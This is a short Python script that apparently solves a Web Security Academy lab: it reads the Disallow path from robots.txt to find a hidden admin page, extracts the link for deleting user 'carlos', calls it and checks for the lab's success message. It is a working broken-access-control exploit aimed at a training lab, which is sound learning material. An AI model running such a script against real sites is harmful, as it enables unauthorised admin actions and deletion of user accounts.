import requests
from urllib.parse import urljoin
from bs4 import BeautifulSoup

base_url = input("Enter lab URL: ")
# base_url = "https://0af8002b039b14e6803dad4700fe0075.web-security-academy.net"

robots = "robots.txt"

session = requests.Session()

response = session.get(urljoin(base_url, robots))

print("=" * 60)
print("Getting sensitive URLs from robots.txt: ")

for line in response.text.splitlines():
    if line.startswith("Disallow:"):
        disallow_url = line.split(":", 1)[1].strip()
        print(disallow_url)

print("=" * 60)

response = session.get(urljoin(base_url, disallow_url))

print("Getting carlos delete link: ")

soup = BeautifulSoup(response.text, "html.parser")

link = soup.find(
    "a",
    href=lambda href: href and "username=carlos" in href
)

if link:
    carlos_delete_link = link["href"]
    print(carlos_delete_link)

print("=" * 60)

response = session.get(urljoin(base_url, carlos_delete_link))

if "User deleted successfully!" in response.text:
    print("[+] User deleted successfully")
else:
    print("[-] User deletion failed")

response = session.get(base_url)
# print(response.text)
print("=" * 60)
if "Congratulations" in response.text:
    print("[+] Lab Solved!")
else:
    print("[!] Lab Not Solved")
print("=" * 60)